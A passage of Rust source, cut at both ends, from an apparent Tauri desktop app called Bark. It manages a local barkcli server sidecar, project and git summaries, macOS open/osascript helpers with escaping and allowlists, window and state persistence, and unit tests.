        }
    }
    Some(summary)
}

fn count_files(dir: &Path, extension: &str) -> usize {
    fs::read_dir(dir)
        .map(|entries| {
            entries
                .flatten()
                .filter(|entry| {
                    entry.path().extension().and_then(|ext| ext.to_str()) == Some(extension)
                })
                .count()
        })
        .unwrap_or(0)
}

fn modified_epoch(path: &Path) -> Option<i64> {
    fs::metadata(path)
        .ok()?
        .modified()
        .ok()?
        .duration_since(UNIX_EPOCH)
        .ok()
        .map(|duration| duration.as_secs() as i64)
}

fn latest(current: Option<i64>, candidate: Option<i64>) -> Option<i64> {
    match (current, candidate) {
        (Some(a), Some(b)) => Some(a.max(b)),
        (Some(a), None) => Some(a),
        (None, Some(b)) => Some(b),
        (None, None) => None,
    }
}

fn parse_git_status_branch(header: &str) -> Option<String> {
    let rest = header.strip_prefix("## ")?.trim();
    if rest.starts_with("No commits yet on ") || rest.starts_with("Initial commit on ") {
        return None;
    }
    if rest == "HEAD (no branch)" {
        return Some("HEAD".to_string());
    }
    let branch = rest.split("...").next().unwrap_or(rest).trim();
    if branch.is_empty() {
        None
    } else {
        Some(branch.to_string())
    }
}

fn parse_git_log_entry(output: &str) -> (Option<String>, Option<i64>) {
    if let Some((ts, subject)) = output.split_once('\0') {
        let last_commit_at = ts.trim().parse::<i64>().ok();
        let last_commit = Some(subject.trim().to_string());
        (last_commit, last_commit_at)
    } else {
        (None, None)
    }
}

fn git_summary(path: &Path) -> Option<ProjectGitSummary> {
    if !path.join(".git").exists() {
        return None;
    }
    let status = git_output(path, &["status", "--porcelain=v1", "--branch"])?;
    let mut lines = status.lines();
    let header = lines.next()?;
    let branch = parse_git_status_branch(header)?;
    let changes = lines.filter(|line| !line.trim().is_empty()).count();
    let (last_commit, last_commit_at) = git_output(path, &["log", "-1", "--format=%ct%x00%s"])
        .map(|entry| parse_git_log_entry(&entry))
        .unwrap_or((None, None));
    Some(ProjectGitSummary {
        branch,
        clean: changes == 0,
        changes,
        last_commit,
        last_commit_at,
    })
}

fn git_output(path: &Path, args: &[&str]) -> Option<String> {
    // Remove repo-redirecting variables inherited from the launching shell;
    // a stale GIT_INDEX_FILE breaks git commands in linked worktrees.
    let mut command = Command::new("git");
    for key in [
        "GIT_INDEX_FILE",
        "GIT_DIR",
        "GIT_WORK_TREE",
        "GIT_OBJECT_DIRECTORY",
        "GIT_ALTERNATE_OBJECT_DIRECTORIES",
        "GIT_COMMON_DIR",
        "GIT_NAMESPACE",
        "GIT_PREFIX",
    ] {
        command.env_remove(key);
    }
    let output = command
        .arg("-C")
        .arg(path)
        .args(args)
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    Some(String::from_utf8_lossy(&output.stdout).trim().to_string())
}

fn summarize_projects_parallel(
    paths: &[PathBuf],
    current: &Path,
    saved_names: &HashMap<String, String>,
) -> Vec<ProjectSummary> {
    if paths.is_empty() {
        return Vec::new();
    }
    let worker_count = paths.len().min(MAX_SUMMARY_WORKERS);
    if worker_count <= 1 {
        return paths
            .iter()
            .map(|path| summarize_project(path, path == current, saved_names))
            .collect();
    }
    let next_index = AtomicUsize::new(0);
    let results: Vec<Mutex<Option<ProjectSummary>>> =
        (0..paths.len()).map(|_| Mutex::new(None)).collect();
    std::thread::scope(|scope| {
        for _ in 0..worker_count {
            scope.spawn(|| loop {
                let idx = next_index.fetch_add(1, Ordering::Relaxed);
                if idx >= paths.len() {
                    break;
                }
                let path = &paths[idx];
                let summary = summarize_project(path, path == current, saved_names);
                *results[idx].lock().unwrap() = Some(summary);
            });
        }
    });
    results
        .into_iter()
        .map(|slot| slot.into_inner().unwrap().expect("summary slot populated"))
        .collect()
}

fn collect_project_summaries_with_loader(
    current: &Path,
    load: impl FnOnce() -> Option<serde_json::Value>,
) -> Vec<ProjectSummary> {
    let stored = load();
    let paths = deduplicated_project_paths(current, stored.as_ref());
    let saved_names = saved_project_names(stored.as_ref());
    summarize_projects_parallel(&paths, current, &saved_names)
}

fn collect_available_projects(
    current: &Path,
    stored: Option<&serde_json::Value>,
) -> Vec<DesktopProject> {
    let paths = deduplicated_project_paths(current, stored);
    let saved_names = saved_project_names(stored);
    paths
        .into_iter()
        .filter(|path| project_is_available(path))
        .map(|path| DesktopProject {
            name: resolve_project_name(&path, &saved_names),
            path: path.display().to_string(),
        })
        .collect()
}

#[tauri::command]
async fn project_summaries(state: State<'_, ServerState>) -> Result<Vec<ProjectSummary>, String> {
    let current = {
        let runtime = state.runtime.lock().unwrap();
        runtime.project.clone()
    };
    tauri::async_runtime::spawn_blocking(move || {
        collect_project_summaries_with_loader(&current, load_state)
    })
    .await
    .map_err(|error| format!("project summaries task failed: {error}"))
}

#[tauri::command]
async fn available_projects(state: State<'_, ServerState>) -> Result<Vec<DesktopProject>, String> {
    let current = {
        let runtime = state.runtime.lock().unwrap();
        runtime.project.clone()
    };
    tauri::async_runtime::spawn_blocking(move || {
        let stored = load_state();
        collect_available_projects(&current, stored.as_ref())
    })
    .await
    .map_err(|error| format!("available projects task failed: {error}"))
}

#[tauri::command]
fn reveal_project(state: State<'_, ServerState>, path: Option<String>) -> bool {
    let current = {
        let Ok(runtime) = state.runtime.lock() else {
            return false;
        };
        runtime.project.clone()
    };
    let stored = load_state();
    let Some(target) = validate_workspace_dir_with_state(path.as_deref(), &current, stored.as_ref())
    else {
        return false;
    };
    Command::new("open")
        .arg("--")
        .arg(target)
        .spawn()
        .map(|mut child| {
            let _ = child.wait();
            true
        })
        .unwrap_or(false)
}

#[tauri::command]
fn open_terminal(state: State<'_, ServerState>, path: Option<String>) -> bool {
    let current = {
        let Ok(runtime) = state.runtime.lock() else {
            return false;
        };
        runtime.project.clone()
    };
    let stored = load_state();
    let Some(target) = validate_workspace_dir_with_state(path.as_deref(), &current, stored.as_ref())
    else {
        return false;
    };
    Command::new("open")
        .args(["-a", "Terminal", "--"])
        .arg(target)
        .spawn()
        .map(|mut child| {
            let _ = child.wait();
            true
        })
        .unwrap_or(false)
}

#[tauri::command]
fn open_logs() -> bool {
    let Some(home) = std::env::var_os("HOME") else {
        return false;
    };
    let path = PathBuf::from(home).join("Library/Logs/barkcli/server.log");
    if !path.is_file() {
        return false;
    }
    Command::new("open")
        .arg(path)
        .spawn()
        .map(|mut child| {
            let _ = child.wait();
            true
        })
        .unwrap_or(false)
}

#[tauri::command]
fn notify(title: String, body: String) -> bool {
    let escape = |value: &str| {
        value
            .replace('\\', "\\\\")
            .replace('"', "\\\"")
            .replace(['\n', '\r'], " ")
    };
    let script = format!(
        "display notification \"{}\" with title \"{}\"",
        escape(&body),
        escape(&title)
    );
    Command::new("osascript")
        .args(["-e", script.as_str()])
        .spawn()
        .map(|mut child| {
            let _ = child.wait();
            true
        })
        .unwrap_or(false)
}

/// Open the official provider login in Terminal. Only allowlisted commands are
/// accepted; the web app can never execute arbitrary shell strings.
#[tauri::command]
fn open_provider_login(provider: String, command: Option<String>) -> bool {
    let Some(allowed_cmd) = resolve_provider_login_command(&provider, command.as_deref()) else {
        return false;
    };
    let script = format!(
        "tell application \"Terminal\" to do script \"{}\"",
        allowed_cmd.replace('\\', "\\\\").replace('"', "\\\"")
    );
    Command::new("osascript")
        .args(["-e", script.as_str()])
        .status()
        .map(|status| status.success())
        .unwrap_or(false)
}

#[tauri::command]
fn open_external_url(url: String) -> bool {
    // Only http(s): a settings pane must never be able to run a local app.
    let trimmed = url.trim();
    if !is_safe_external_url(trimmed) {
        return false;
    }
    Command::new("open")
        .arg("--")
        .arg(trimmed)
        .spawn()
        .map(|mut child| {
            let _ = child.wait();
            true
        })
        .unwrap_or(false)
}

#[cfg(unix)]
unsafe fn libc_kill(pid: i32) {
    // Avoid a libc dependency for one call.
    extern "C" {
        fn kill(pid: i32, sig: i32) -> i32;
    }
    kill(pid, 15);
}

/// A double-clicked `.app` has no terminal. Surface startup failures in a
/// native dialog, while still printing to stderr for `open`/CLI launches.
fn fatal(message: &str) -> ! {
    eprintln!("{}", message);
    let _ = rfd::MessageDialog::new()
        .set_title("Bark")
        .set_level(rfd::MessageLevel::Error)
        .set_description(message)
        .show();
    std::process::exit(1);
}

/// SIGTERM first so `serve --app` removes its pid files, then force-kill if it
/// does not exit within four seconds.
fn stop_child(child: &mut Child) {
    #[cfg(unix)]
    unsafe {
        libc_kill(child.id() as i32);
    }
    let deadline = Instant::now() + Duration::from_secs(4);
    while Instant::now() < deadline {
        if let Ok(Some(_)) = child.try_wait() {
            return;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let _ = child.kill();
    let _ = child.wait();
}

/// Headless launch used by `desktop/scripts/smoke-app.sh`.
///
/// Starts the same sidecar with the same environment as a normal launch,
/// prints one JSON line with the private port/token, then stays alive long
/// enough for the script to probe the API before stopping the sidecar.
fn run_smoke(project: &Path) -> Result<(), String> {
    let bin = barkcli_bin().ok_or_else(|| {
        "Could not find the `barkcli` binary. Build it first: cargo build -p barkcli".to_string()
    })?;
    let port = free_port();
    let token = random_token();
    let mut child = spawn_server(&bin, project, port, &token)
        .map_err(|e| format!("Failed to start barkcli: {}", e))?;

    if let Err(e) = wait_for_server(&mut child, port, Duration::from_secs(20)) {
        stop_child(&mut child);
        return Err(e);
    }

    println!(
        "{}",
        serde_json::json!({
            "status": "ready",
            "port": port,
            "token": token,
            "pid": child.id(),
        })
    );
    let _ = std::io::stdout().flush();

    let seconds = std::env::var("BARKCLI_SMOKE_SECS")
        .ok()
        .and_then(|value| value.parse::<u64>().ok())
        .unwrap_or(30);
    std::thread::sleep(Duration::from_secs(seconds));
    stop_child(&mut child);
    Ok(())
}

/// Finder launches inherit launchd's minimal PATH. Agents installed in
/// `~/.opencode/bin`, `~/.local/bin`, Homebrew, etc. must still be visible to
/// provider probing and to AI runs.
fn augmented_path() -> OsString {
    let mut dirs: Vec<PathBuf> = Vec::new();

    if let Some(home) = std::env::var_os("HOME") {
        let home = PathBuf::from(home);
        for rel in [
            ".opencode/bin",
            ".local/bin",
            ".cargo/bin",
            ".bun/bin",
            ".volta/bin",
            ".npm-global/bin",
            "Library/pnpm",
            ".local/share/mise/shims",
        ] {
            push_unique(&mut dirs, home.join(rel));
        }
    }

    for dir in [
        "/opt/homebrew/bin",
        "/usr/local/bin",
        "/usr/bin",
        "/bin",
        "/usr/sbin",
        "/sbin",
    ] {
        push_unique(&mut dirs, PathBuf::from(dir));
    }

    if let Some(path) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&path) {
            push_unique(&mut dirs, dir);
        }
    }

    std::env::join_paths(&dirs).unwrap_or_else(|_| std::env::var_os("PATH").unwrap_or_default())
}

fn push_unique(dirs: &mut Vec<PathBuf>, dir: PathBuf) {
    if !dir.as_os_str().is_empty() && !dirs.contains(&dir) {
        dirs.push(dir);
    }
}

/// The UI the sidecar should serve. In a bundle this is
/// `Contents/Resources/web/dist`; in development it is the repo's `web/dist`.
/// Passing it explicitly stops a project-local `web/dist` from overriding the
/// app the user launched.
fn bundled_web_dist() -> Option<PathBuf> {
    if let Ok(exe) = std::env::current_exe() {
        if let Some(macos) = exe.parent() {
            if let Some(contents) = macos.parent() {
                let bundled = contents.join("Resources").join("web").join("dist");
                if bundled.is_dir() {
                    return Some(bundled);
                }
            }
            let sibling = macos.join("..").join("web").join("dist");
            if sibling.is_dir() {
                return Some(sibling);
            }
        }
    }

    let dev = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../web/dist");
    if dev.is_dir() {
        return Some(dev);
    }
    None
}

fn log_file() -> Option<fs::File> {
    let home = std::env::var_os("HOME")?;
    let dir = PathBuf::from(home)
        .join("Library")
        .join("Logs")
        .join("barkcli");
    fs::create_dir_all(&dir).ok()?;
    fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(dir.join("server.log"))
        .ok()
}

fn pipe_logs<R: std::io::Read + Send + 'static>(reader: R, label: &'static str) {
    let mut log = log_file();
    std::thread::spawn(move || {
        for line in BufReader::new(reader).lines().map_while(Result::ok) {
            eprintln!("[barkcli:{}] {}", label, line);
            if let Some(file) = log.as_mut() {
                let _ = writeln!(file, "{} {}", label, line);
            }
        }
    });
}

fn cleanup_stale_app_server(project: &Path) {
    let pid_file = project.join(".board").join("server-app.pid");
    let info_file = project.join(".board").join("server-app.json");
    if let Ok(text) = fs::read_to_string(&pid_file) {
        if let Ok(pid) = text.trim().parse::<i32>() {
            if pid > 1 && pid != std::process::id() as i32 {
                #[cfg(unix)]
                unsafe {
                    libc_kill(pid);
                }
                std::thread::sleep(Duration::from_millis(120));
            }
        }
    }
    let _ = fs::remove_file(&pid_file);
    let _ = fs::remove_file(&info_file);
}

fn spawn_server(bin: &Path, project: &Path, port: u16, token: &str) -> std::io::Result<Child> {
    cleanup_stale_app_server(project);
    let port_arg = port.to_string();
    let mut cmd = Command::new(bin);
    cmd.args([
        "serve",
        "--app",
        "--host",
        "127.0.0.1",
        "--port",
        port_arg.as_str(),
        "--token",
        token,
    ])
    .current_dir(project)
    .env("BARKCLI_PROJECT", project)
    .env("PATH", augmented_path())
    // Keep the pipes drained; a full stdout buffer would stall the server.
    .stdout(Stdio::piped())
    .stderr(Stdio::piped());

    if let Some(dist) = bundled_web_dist() {
        cmd.env("BARKCLI_WEB_DIST", dist);
    }

    let mut child = cmd.spawn()?;

    if let Some(stdout) = child.stdout.take() {
        pipe_logs(stdout, "stdout");
    }
    if let Some(stderr) = child.stderr.take() {
        pipe_logs(stderr, "stderr");
    }

    Ok(child)
}

fn wait_for_server(child: &mut Child, port: u16, timeout: Duration) -> Result<(), String> {
    let deadline = Instant::now() + timeout;
    while Instant::now() < deadline {
        // A second live server makes `--app` exit(3) instead of splitting
        // state; surface that immediately instead of waiting out the timeout.
        if let Ok(Some(status)) = child.try_wait() {
            return Err(format!(
                "barkcli exited before the app was ready ({}). Is another server running?",
                status
            ));
        }
        if TcpStream::connect_timeout(
            &format!("127.0.0.1:{}", port).parse().unwrap(),
            Duration::from_millis(150),
        )
        .is_ok()
        {
            return Ok(());
        }
        std::thread::sleep(Duration::from_millis(80));
    }
    Err(format!("barkcli did not become ready on port {}", port))
}

fn free_port() -> u16 {
    TcpListener::bind(("127.0.0.1", 0))
        .and_then(|l| l.local_addr())
        .map(|a| a.port())
        .unwrap_or(4321)
}

fn random_token() -> String {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    format!("{:x}{:x}", std::process::id(), nanos)
}

/// Find the barkcli binary: explicit env, next to the app (bundled sidecar),
/// the dev build output, or PATH.
fn barkcli_bin() -> Option<PathBuf> {
    if let Some(p) = std::env::var_os("BARKCLI_BIN") {
        let p = PathBuf::from(p);
        if p.is_file() {
            return Some(p);
        }
    }

    let dev = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../target/debug/barkcli");

    // In development, always use the workspace build. Tauri copies the
    // sidecar next to the binary at build time, which goes stale the moment
    // `barkcli` is rebuilt — that is exactly how a fixed server kept running
    // as an old one during this milestone.
    if cfg!(debug_assertions) && dev.is_file() {
        return Some(dev);
    }

    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            let sibling = dir.join("barkcli");
            if sibling.is_file() {
                return Some(sibling);
            }
        }
    }

    if dev.is_file() {
        return Some(dev);
    }

    let out = Command::new("which").arg("barkcli").output().ok()?;
    if out.status.success() {
        let p = String::from_utf8_lossy(&out.stdout).trim().to_string();
        if !p.is_empty() {
            return Some(PathBuf::from(p));
        }
    }
    None
}

fn resolve_project() -> Option<PathBuf> {
    if let Some(p) = std::env::var_os("BARKCLI_PROJECT") {
        let p = PathBuf::from(p);
        if p.is_dir() {
            return Some(p);
        }
    }

    let args: Vec<String> = std::env::args().collect();
    if let Some(i) = args.iter().position(|a| a == "--project") {
        if let Some(p) = args.get(i + 1) {
            let p = PathBuf::from(p);
            if p.is_dir() {
                return Some(p);
            }
        }
    }

    if let Some(saved) = load_project() {
        let path = PathBuf::from(saved);
        if path.is_dir() {
            return Some(path);
        }
    }

    if let Ok(cwd) = std::env::current_dir() {
        if let Some(p) = find_upwards(&cwd) {
            return Some(p);
        }
    }

    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            if let Some(p) = find_upwards(dir) {
                return Some(p);
            }
        }
    }

    // Last resort: native folder picker (first launch of a bundled app).
    rfd::FileDialog::new()
        .set_title("Open a barkcli project")
        .pick_folder()
}

fn find_upwards(start: &Path) -> Option<PathBuf> {
    let mut cur = start.canonicalize().ok()?;
    loop {
        if cur.join(".board").is_dir() || cur.join(".git").is_dir() {
            return Some(cur);
        }
        if !cur.pop() {
            return None;
        }
    }
}

fn state_path() -> Option<PathBuf> {
    let home = std::env::var_os("HOME")?;
    Some(
        PathBuf::from(home)
            .join("Library")
            .join("Application Support")
            .join("barkcli")
            .join("app.json"),
    )
}

fn load_state() -> Option<serde_json::Value> {
    let text = fs::read_to_string(state_path()?).ok()?;
    serde_json::from_str(&text).ok()
}

fn load_project() -> Option<String> {
    load_state()?
        .get("project")?
        .as_str()
        .map(|s| s.to_string())
}

fn load_window_geometry() -> Option<WindowGeometry> {
    let state = load_state()?;
    let window = state.get("window")?;
    let width = window.get("width")?.as_f64()?;
    let height = window.get("height")?.as_f64()?;
    let x = window.get("x")?.as_f64()?;
    let y = window.get("y")?.as_f64()?;
    if !width.is_finite() || !height.is_finite() || !x.is_finite() || !y.is_finite() {
        return None;
    }
    Some(WindowGeometry {
        width,
        height,
        x,
        y,
    })
}

fn update_state(update: impl FnOnce(&mut serde_json::Map<String, serde_json::Value>)) {
    let Some(path) = state_path() else { return };
    let mut value = fs::read_to_string(&path)
        .ok()
        .and_then(|text| serde_json::from_str::<serde_json::Value>(&text).ok())
        .unwrap_or_else(|| serde_json::json!({}));
    let Some(map) = value.as_object_mut() else {
        return;
    };
    update(map);
    if let Some(parent) = path.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::write(
        path,
        serde_json::to_string_pretty(&value).unwrap_or_default(),
    );
}

fn remember_project(project: &Path) {
    let entry = DesktopProject::from(project);
    let path = entry.path.clone();
    let value = serde_json::to_value(&entry).unwrap_or_else(|_| serde_json::json!({}));
    update_state(|state| {
        state.insert("project".into(), serde_json::Value::String(path.clone()));
        let mut recent = state
            .get("recent")
            .and_then(|value| value.as_array())
            .cloned()
            .unwrap_or_default();
        recent
            .retain(|item| item.get("path").and_then(|path| path.as_str()) != Some(path.as_str()));
        recent.insert(0, value);
        recent.truncate(8);
        state.insert("recent".into(), serde_json::Value::Array(recent));
    });
}

fn remember_window_state(app: &AppHandle) {
    let Some(window) = app.get_webview_window("main") else {
        return;
    };
    let Ok(size) = window.inner_size() else {
        return;
    };
    let Ok(position) = window.outer_position() else {
        return;
    };
    let scale = window.scale_factor().unwrap_or(1.0);
    if scale <= 0.0 {
        return;
    }
    update_state(|state| {
        state.insert(
            "window".into(),
            serde_json::json!({
                "width": size.width as f64 / scale,
                "height": size.height as f64 / scale,
                "x": position.x as f64 / scale,
                "y": position.y as f64 / scale,
            }),
        );
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn forgetting_a_project_drops_every_spelling_of_it() {
        let mut state = serde_json::json!({
            "project": "/work/keep",
            "recent": [
                { "name": "keep", "path": "/work/keep" },
                { "name": "gone", "path": "/tmp/gone" },
                { "name": "gone", "path": "/private/tmp/gone" },
                { "name": "other", "path": "/work/other" }
            ],
            "saved_projects": [
                { "name": "gone", "path": "/private/tmp/gone" }
            ]
        });
        let map = state.as_object_mut().unwrap();
        drop_projects_matching(map, &project_identity("/tmp/gone"));

        let recent = map.get("recent").and_then(|value| value.as_array()).cloned().unwrap();
        let names: Vec<String> = recent
            .iter()
            .map(|entry| entry.get("path").and_then(|path| path.as_str()).unwrap_or("").to_string())
            .collect();
        assert_eq!(names, vec!["/work/keep".to_string(), "/work/other".to_string()]);
        assert!(map
            .get("saved_projects")
            .and_then(|value| value.as_array())
            .map(|saved| saved.is_empty())
            .unwrap_or(false));
        // The current project pointer is never rewritten by a removal.
        assert_eq!(map.get("project").and_then(|value| value.as_str()), Some("/work/keep"));
    }

    #[test]
    fn forget_project_cleans_the_state_and_registry_files() {
        // Runs against a throwaway HOME so the real Bark state is untouched.
        let home = std::env::temp_dir().join(format!("bark-home-{}", random_token()));
        let state_dir = home.join("Library/Application Support/barkcli");
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(home.join(".barkcli")).unwrap();
        fs::write(
            state_dir.join("app.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "project": "/work/keep",
                "recent": [
                    { "name": "keep", "path": "/work/keep" },
                    { "name": "gone", "path": "/tmp/gone" },
                    { "name": "gone", "path": "/private/tmp/gone" }
                ],
                "saved_projects": [{ "name": "gone", "path": "/tmp/gone" }],
                "window": { "width": 1440.0, "height": 900.0, "x": 0.0, "y": 0.0 }
            }))
            .unwrap(),
        )
        .unwrap();
        fs::write(
            home.join(".barkcli/recent-projects.json"),
            serde_json::to_string_pretty(&serde_json::json!(["/work/keep", "/tmp/gone"])).unwrap(),
        )
        .unwrap();

        let previous = std::env::var_os("HOME");
        std::env::set_var("HOME", &home);
        assert!(forget_project("/tmp/gone".into()));
        assert!(!forget_project("  ".into()));

        let saved: serde_json::Value =
            serde_json::from_slice(&fs::read(state_dir.join("app.json")).unwrap()).unwrap();
        let recent = saved.get("recent").and_then(|value| value.as_array()).cloned().unwrap();
        assert_eq!(recent.len(), 1);
        assert_eq!(recent[0].get("path").and_then(|path| path.as_str()), Some("/work/keep"));
        assert_eq!(
            saved.get("saved_projects").and_then(|value| value.as_array()).map(|list| list.len()),
            Some(0)
        );
        // Window geometry and the current project survive a removal.
        assert!(saved.get("window").is_some());
        assert_eq!(saved.get("project").and_then(|value| value.as_str()), Some("/work/keep"));

        let registry: Vec<String> =
            serde_json::from_slice(&fs::read(home.join(".barkcli/recent-projects.json")).unwrap())
                .unwrap();
        assert_eq!(registry, vec!["/work/keep".to_string()]);

        match previous {
            Some(value) => std::env::set_var("HOME", value),
            None => std::env::remove_var("HOME"),
        }
        let _ = fs::remove_dir_all(home);
    }

    #[test]
    fn tmp_and_private_tmp_name_the_same_project() {
        assert_eq!(project_identity("/tmp/bark-ui-test"), project_identity("/private/tmp/bark-ui-test"));
        assert_eq!(project_identity("/tmp/bark-ui-test/"), project_identity("/tmp/bark-ui-test"));
        assert_ne!(project_identity("/tmp/a"), project_identity("/tmp/b"));
    }

    #[test]
    fn thread_preferences_keep_drafts_and_choices_without_accepting_arbitrary_keys() {
        let directory = std::env::temp_dir().join(format!("bark-thread-preferences-{}", random_token()));
        let path = directory.join("thread-preferences.json");
        write_thread_preference_at(&path, "bark:draft:v1:/project:dev:new".into(), Some("Keep this prompt".into())).unwrap();
        write_thread_preference_at(&path, "bark:agent:v1:/project:dev".into(), Some("codex".into())).unwrap();
        let saved: serde_json::Value = serde_json::from_slice(&fs::read(&path).unwrap()).unwrap();
        assert_eq!(saved["bark:draft:v1:/project:dev:new"], "Keep this prompt");
        assert_eq!(saved["bark:agent:v1:/project:dev"], "codex");
        assert!(write_thread_preference_at(&path, "auth-token".into(), Some("must not be stored".into())).is_err());
        write_thread_preference_at(&path, "bark:draft:v1:/project:dev:new".into(), None).unwrap();
        let cleared: serde_json::Value = serde_json::from_slice(&fs::read(&path).unwrap()).unwrap();
        assert!(cleared["bark:draft:v1:/project:dev:new"].is_null());
        assert_eq!(cleared["bark:agent:v1:/project:dev"], "codex");
        fs::remove_dir_all(directory).unwrap();
    }

    #[test]
    fn sidebar_preferences_survive_reloads_and_reject_invalid_replacements() {
        let directory = std::env::temp_dir().join(format!("bark-sidebar-{}", random_token()));
        let path = directory.join("sidebar-layout.json");
        assert_eq!(read_sidebar_layout(&path).unwrap(), None);
        let layout = serde_json::json!({
            "version": 1,
            "groups": [{ "id": "build", "label": "My workflow", "items": ["review", "chat"] }],
            "hidden": ["code"]
        });
        write_sidebar_layout(&path, layout.clone()).unwrap();
        assert_eq!(read_sidebar_layout(&path).unwrap(), Some(layout.clone()));
        assert!(write_sidebar_layout(&path, serde_json::json!({"version": 2})).is_err());
        assert_eq!(read_sidebar_layout(&path).unwrap(), Some(layout));
        fs::remove_dir_all(directory).unwrap();
    }

    #[test]
    fn augmented_path_prepends_agent_bins_and_keeps_existing() {
        let parts: Vec<PathBuf> = std::env::split_paths(&augmented_path()).collect();

        assert!(parts.contains(&PathBuf::from("/opt/homebrew/bin")));
        assert!(parts.contains(&PathBuf::from("/usr/local/bin")));

        if let Some(home) = std::env::var_os("HOME") {
            assert!(parts.contains(&PathBuf::from(&home).join(".opencode/bin")));
            assert!(parts.contains(&PathBuf::from(&home).join(".local/bin")));
        }

        if let Some(existing) = std::env::var_os("PATH") {
            for dir in std::env::split_paths(&existing) {
                assert!(
                    parts.contains(&dir),
                    "missing inherited PATH entry: {:?}",
                    dir
                );
            }
        }

        let mut deduped = parts.clone();
        deduped.dedup();
        assert_eq!(parts, deduped, "augmented PATH contains duplicates");
    }

    #[test]
    fn dev_web_dist_is_the_repo_build() {
        let expected = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../web/dist");
        if !expected.is_dir() {
            // `cargo test` in the desktop crate is allowed before the web
            // build; the bundle verifier is the gate that requires it.
            return;
        }
        let dist = bundled_web_dist().expect("web/dist should exist for dev builds");
        assert!(dist.ends_with("web/dist"));
    }

    fn run_git_cmd(dir: &Path, args: &[&str]) {
        let mut command = Command::new("git");
        for key in [
            "GIT_INDEX_FILE",
            "GIT_DIR",
            "GIT_WORK_TREE",
            "GIT_OBJECT_DIRECTORY",
            "GIT_ALTERNATE_OBJECT_DIRECTORIES",
            "GIT_COMMON_DIR",
            "GIT_NAMESPACE",
            "GIT_PREFIX",
        ] {
            command.env_remove(key);
        }
        let output = command
            .arg("-C")
            .arg(dir)
            .args(args)
            .output()
            .expect("failed to execute git");
        assert!(
            output.status.success(),
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn git_summary_matches_expected_values_across_repo_states() {
        let root = std::env::temp_dir().join(format!("bark-git-summary-{}", random_token()));
        fs::create_dir_all(&root).unwrap();

        // 1. Repository with zero commits (unborn branch) returns None,
        // matching `git rev-parse --abbrev-ref HEAD` exit 128.
        let unborn = root.join("unborn");
        fs::create_dir_all(&unborn).unwrap();
        run_git_cmd(&unborn, &["init", "-b", "main"]);
        assert!(git_summary(&unborn).is_none());

        // 2. Normal branch with a clean working tree.
        let repo = root.join("repo");
        fs::create_dir_all(&repo).unwrap();
        run_git_cmd(&repo, &["init", "-b", "main"]);
        run_git_cmd(&repo, &["config", "user.email", "test@barkcli.dev"]);
        run_git_cmd(&repo, &["config", "user.name", "Bark Test"]);
        fs::write(repo.join("README.md"), "hello\n").unwrap();
        run_git_cmd(&repo, &["add", "README.md"]);
        run_git_cmd(&repo, &["commit", "-m", "Initial commit"]);

        let expected_ts = git_output(&repo, &["log", "-1", "--format=%ct"])
            .and_then(|value| value.parse::<i64>().ok());
        assert!(expected_ts.is_some());

        let clean = git_summary(&repo).expect("clean repo summary");
        assert_eq!(clean.branch, "main");
        assert!(clean.clean);
        assert_eq!(clean.changes, 0);
        assert_eq!(clean.last_commit.as_deref(), Some("Initial commit"));
        assert_eq!(clean.last_commit_at, expected_ts);

        // 3. Dirty working tree (modified tracked file + untracked file).
        fs::write(repo.join("README.md"), "changed\n").unwrap();
        fs::write(repo.join("untracked.txt"), "new\n").unwrap();
        let dirty = git_summary(&repo).expect("dirty repo summary");
        assert_eq!(dirty.branch, "main");
        assert!(!dirty.clean);
        assert_eq!(dirty.changes, 2);
        assert_eq!(dirty.last_commit.as_deref(), Some("Initial commit"));
        assert_eq!(dirty.last_commit_at, expected_ts);

        // 4. Detached HEAD.
        run_git_cmd(&repo, &["checkout", "--", "README.md"]);
        fs::remove_file(repo.join("untracked.txt")).unwrap();
        run_git_cmd(&repo, &["checkout", "--detach", "HEAD"]);
        let detached = git_summary(&repo).expect("detached HEAD summary");
        assert_eq!(detached.branch, "HEAD");
        assert!(detached.clean);
        assert_eq!(detached.changes, 0);
        assert_eq!(detached.last_commit.as_deref(), Some("Initial commit"));
        assert_eq!(detached.last_commit_at, expected_ts);

        // 5. Upstream tracking and unborn header parsing helpers.
        assert_eq!(
            parse_git_status_branch("## feat/async...origin/feat/async [ahead 2, behind 1]"),
            Some("feat/async".to_string())
        );
        assert_eq!(parse_git_status_branch("## HEAD (no branch)"), Some("HEAD".to_string()));
        assert_eq!(parse_git_status_branch("## No commits yet on main"), None);
        assert_eq!(parse_git_status_branch("## Initial commit on master"), None);

        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn parallel_project_summaries_preserves_order_and_reads_state_once() {
        let root = std::env::temp_dir().join(format!("bark-parallel-summaries-{}", random_token()));
        let mut dirs = Vec::new();
        for idx in 0..14 {
            let dir = root.join(format!("proj-{idx:02}"));
            fs::create_dir_all(dir.join(".board")).unwrap();
            fs::write(
                dir.join("dev.board"),
                "cards:\n  - title: Task\n    column: todo\n",
            )
            .unwrap();
            dirs.push(dir);
        }

        let recent: Vec<serde_json::Value> = dirs[1..8]
            .iter()
            .map(|dir| {
                serde_json::json!({
                    "name": dir.file_name().unwrap().to_str().unwrap(),
                    "path": dir.display().to_string(),
                })
            })
            .collect();
        let saved: Vec<serde_json::Value> = dirs[6..14]
            .iter()
            .enumerate()
            .map(|(offset, dir)| {
                serde_json::json!({
                    "name": format!("Custom {}", offset + 6),
                    "path": dir.display().to_string(),
                })
            })
            .collect();
        let state = serde_json::json!({
            "recent": recent,
            "saved_projects": saved,
        });

        let read_count = AtomicUsize::new(0);
        let summaries = collect_project_summaries_with_loader(&dirs[0], || {
            read_count.fetch_add(1, Ordering::SeqCst);
